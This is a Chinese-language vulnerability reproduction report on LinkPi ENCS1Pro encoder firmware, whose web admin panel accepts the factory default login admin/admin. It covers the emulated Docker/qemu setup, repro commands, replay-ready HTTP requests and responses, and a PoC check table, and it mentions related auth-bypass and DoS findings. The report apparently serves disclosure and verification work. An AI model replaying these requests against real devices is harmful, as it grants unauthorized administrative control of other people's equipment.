# VULN-default-admin-creds —— LinkPi ENCS1Pro 20260930 出厂默认管理员凭据 `admin/admin` 可直接登录管理后台（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENCS1Pro（SigmaStar SS928V100，ARM aarch64），固件 build **20260930**
  （镜像 digest：`sha256:c4e3d9728c2f06a90bdd4b4c6f94fc2b228fda8924bc8faa8be6e3c9a751c506`）
- 组件：Web 登录 `/link/action.php`（`Link\Api\Common::login`）
- 根因：
  - `/link/config/passwd.json` 出厂 `admin` 的口令哈希为 md5("admin") = `21232f297a57a5a743894a0e4a801fc3`，且未强制首次改密。
  - 登录接口 `/link/action.php`（`u=admin&p=admin`）直接下发会话 Cookie。
- 触发：`POST /link/action.php`，`u=admin&p=admin` → 302 到 `/dashboard.php` 并带 Set-Cookie；用该 Cookie 访问 `/dashboard.php` 与 `/sys.php` 200。
- 可观察现象（实测）：
  - 错误口令登录后 `/dashboard.php` 仍 302 登录（对照组）。
  - admin/admin 登录后 `/dashboard.php` 与 `/sys.php` 返回 200（会话有效）。
- 证据：`evidence/VULN-default-admin-creds.pcap`（108 帧，sha256 `db990a15c5dadae57378c77650bf765608b5dc09b4ed75a8abd456064af5ef8f`）、`poc/VULN-default-admin-creds.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：无（出厂默认）。
- 触发条件：访问 Web 端口 80。
- 不覆盖：`superadmin` 的默认口令（hash `8136684ebace0b40094d37aecf66269f` 未破解）；设备首次开机初始化流程是否在真机提示改密（未验证）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-encs1pro-20260930.zip`（195,911,448 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS928/rootfs/rootfs-encs1pro-20260930.zip`；
  需经代理下载）
  - zip sha256：`aeaf0907b39e6fe3ad8258dabb89439196246f50444da5928b8772786c19b858`
  - 包内 `rootfs.ext4` 是 **Android sparse ext4 v1.0**（magic 0xed26ff3a，block=4096，total_blks=256000，
    4272 chunks，395,106,396 字节）sha256：`5b8e0c0ce7b23826573597f0671a0bdefe729d64b9a4b56fac69887c8addccd4`
  - 解包：`python3 tools/sparse_to_raw.py fw/rootfs.ext4 work/rootfs.raw`（raw 1000 MiB，sha256 `a62020ccdb1a0d7ab2f5c62b68f35e01b605d645ec50528d93628c3b829564d6`）
    → `debugfs -R "rdump / extracted/rootfs" work/rootfs.raw`（e2fsprogs 1.47.4，
    `/opt/homebrew/opt/e2fsprogs/sbin/debugfs`）；包内另有 `kernel`、`u-boot.bin`、`record.ext4`、`update.bin`、
    `logo.bin`/`lcd.bin`/`led.bin` 等，未放进镜像。
  - Web 文件核对：`/link/webflex`（499 个文件）与同批 ENC2V2（SS528V100）20260930 逐字节一致
    （`diff -rq` 无差异）；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
    `/usr/nginx/conf` 与同批 ENC2V2（SS528V100）逐字节一致。`/link/shell` 与其仅 `init/chip.sh` 不同
    （芯片初始化）；`/link/bin` 的 aarch64 二进制（NetManager/Monitor/Encoder 等）按 SS928 SDK 重编，
    源码层同源。→ 既有 VULN 的 Web/脚本层根因原样存在。
- **镜像**：`linkpi-encs1pro:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:c4e3d9728c2f06a90bdd4b4c6f94fc2b228fda8924bc8faa8be6e3c9a751c506`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样；**ARM aarch64**（glibc 2.29，`/lib/ld-linux-aarch64.so.1`）。
    宿主机同为 aarch64，但厂商静态二进制是自解包/自重定位启动，在 Apple-silicon 的 Docker VM CPU 上直接执行会
    SIGILL；因此厂商 php-fpm / nginx 都经 `qemu-aarch64-static`（7.2.22，Debian arm64 `qemu-user-static` 包）运行。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（PHP 8.0.28，php-fpm 以 root `-R` 运行）；
    `/usr/nginx/sbin/nginx -p /usr/nginx`（nginx **1.22.1** + nginx-http-flv-module **1.2.4**）。
  - `/usr/nginx/sbin/nginx` 是 lab wrapper（`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.bin "$@"`），
    厂商原二进制未改保留为 `nginx.bin`（sha256 `2f747d4e3e2a6ed905db3c5418ca351c2d778e26d8dd312cd5e46650d9a0c038`）。
    原因：php-fpm 在 qemu-user 下的 `exec()` 是宿主 execve，直接跑静态自解包 nginx 会 SIGILL，
    `relay.php root/setLphAuth` 的 `nginx -s reload` 必须经 wrapper 回到 qemu。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **与其他 LinkPi 20260930 固件的差异**（迁移对照用，对比同批 ENC2V2 SS528V100 与 ENC1）：
  1. 芯片 **SigmaStar SS928V100**（ENCS1Pro；同批 ENC2V2 为 SS528V100，ENC4S/UVC2 为 SS524V100 ARM32），
     **ARM aarch64**（glibc 2.29，`/lib/ld-linux-aarch64.so.1`）；
  2. `/link/webflex`（499 个文件）与 `/usr/nginx/conf` 与同批 ENC2V2（SS528V100）逐字节一致 → Web 层根因原样存在；
  3. **BusyBox v1.31.1**（2023-01-30 15:39:25 CST，md5 `3497401985270feb47a4fe20fe9d207b`，与 ENC2V2 SS528V100 一致）——
     `tar` 拒绝 symlink 成员；
  4. PHP 8.0.28（同批一致）→ `VULN-lph-login-typejuggling-auth-bypass` 仍可达；
  5. **有 `/link/bin/Monitor`**：`app.sh` 的 `mk_mon_monitor` 只对 HI3521DV100 / 3531DV100 / 3531DV200 / 3516CV610
     跳过 Monitor，`chip=SS928V100` 会启动 `sleep 3 && /link/bin/Monitor` → `/RPC6`(7020) 有后端。
     `VULN-jsonrpc-null-deref-dos` 按 Monitor 口径打 `/RPC6`（基线 `remote.getState`）实测 PASS；
  6. `/link/bin` 集合：Encoder、Logger、Monitor、NetManager、OLED、PortCtrl、PTZ、Scriptor、gdb、mqtt、rtc、sls、
     frpc、avahi-daemon、dbus-daemon、gs12170、GSV2011、`onvif/`（`onvif_srvd`、`wsdd`）；本机无 `TFT`；
  7. `/etc/group`：`root::0:`，`audio:x:1001:root` → BusyBox `id` 输出
     `uid=0(root) gid=0(root) groups=0(root),1001(audio)`（gid 仍是 0，组名 root）；
  8. `service.json` 同批一致：telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false；
     `hardware.json`：fac=`ENCS1Pro`、model=`ENCS1Pro`、chip=`SS928V100`、`gpio.type`=sysfs、
     `gpio.name`=`gpio0_0`、`gpio.mux`=`""`、`gpio.index`=`0`；`interfaceV` 为 SDI；`capability` 含 SRT/HLS/webrtc 能力。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_encs1pro_20260930 linkpi-encs1pro:20260930
PORT=$(docker port linkpi_encs1pro_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-default-admin-creds.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-default-admin-creds \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 18 | `POST /link/action.php` | 302 |  |
| 31 | `GET /dashboard.php` | 302 |  |
| 45 | `POST /link/action.php` | 302 |  |
| 57 | `GET /dashboard.php` | 200 |  |
| 79 | `GET /sys.php` | 200 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：无会话访问 `/dashboard.php`

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-f6be2916cdc737defd74e66b
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=4efa35164df2ab0ff8462499c1a9c64d; path=/
Location: /login.php
```

### 第 2 步：对照：错误口令登录

```http
POST /link/action.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 41
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/x-www-form-urlencoded
X-Repro-Nonce: RV-f6be2916cdc737defd74e66b
Connection: close

username=admin&password=wrongpass-control
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: application/json
Set-Cookie: PHPSESSID=8c47ede592708b5b07956e62b0a4a7d6; path=/
Location: /login.php?u=e
```

### 第 3 步：触发：`admin/admin` 默认口令登录（302 + `Set-Cookie: PHPSESSID=…`）

```http
POST /link/action.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 29
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/x-www-form-urlencoded
X-Repro-Nonce: RV-f6be2916cdc737defd74e66b
Connection: close

username=admin&password=admin
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: application/json
Set-Cookie: PHPSESSID=20351f60c1fd49aa275bc1909fcc330f; path=/
Location: /dashboard.php
```

### 第 4 步：重放：带该 Cookie 请求 `/dashboard.php` → 200

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Cookie: PHPSESSID=20351f60c1fd49aa275bc1909fcc330f
X-Repro-Nonce: RV-f6be2916cdc737defd74e66b
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

<!doctype html>
<html lang="uft-8">
 <head>
     
<meta charset="utf-8">
<meta name="renderer" content="webkit"/>
<meta name="force-rendering" content="webkit"/>
<meta http-equiv="X-UA-Compatible" content="IE=edge,chrome=1">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="google" con…
```

### 第 5 步：重放：带该 Cookie 请求 `/sys.php` → 200

```http
GET /sys.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Cookie: PHPSESSID=20351f60c1fd49aa275bc1909fcc330f
X-Repro-Nonce: RV-f6be2916cdc737defd74e66b
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

<!doctype html>
<html lang="uft-8">
<head>
    
<meta charset="utf-8">
<meta name="renderer" content="webkit"/>
<meta name="force-rendering" content="webkit"/>
<meta http-equiv="X-UA-Compatible" content="IE=edge,chrome=1">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="google" content=…
```

## 5. 判定依据（证据）

- `evidence/VULN-default-admin-creds.pcap`：**108 帧**；sha256 `db990a15c5dadae57378c77650bf765608b5dc09b4ed75a8abd456064af5ef8f`
- nonce：`RV-f6be2916cdc737defd74e66b`（MANIFEST 同名；PCAP 原始字节出现 **6** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57931`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php without session -> 302 /login.php: HTTP 302 Location='/login.php'` |
| PASS | `control: wrong password -> login.php?u=e and cookie is not authenticated: login HTTP 302 Location='/login.php?u=e'; dashboard with bad cookie HTTP 302` |
| PASS | `trigger: POST /link/action.php admin/admin redirects to /dashboard.php with a session: HTTP 302 Location='/dashboard.php' Set-Cookie='20351f60c1fd49aa275bc1909fcc330f'` |
| PASS | `replay: GET /dashboard.php with the default-cred session -> 200: HTTP 200 body[:80]='<!doctype html>\r\n<html lang="uft-8">\r\n <head>\r\n     \n<meta charset="utf-8">\n<met'` |
| PASS | `replay: GET /sys.php (session-protected page) -> 200: HTTP 200 body[:80]='<!doctype html>\n<html lang="uft-8">\n<head>\n    \n<meta charset="utf-8">\n<meta nam'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- superadmin 口令破解。
- 真机首次开机向导。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-default-admin-creds.md`
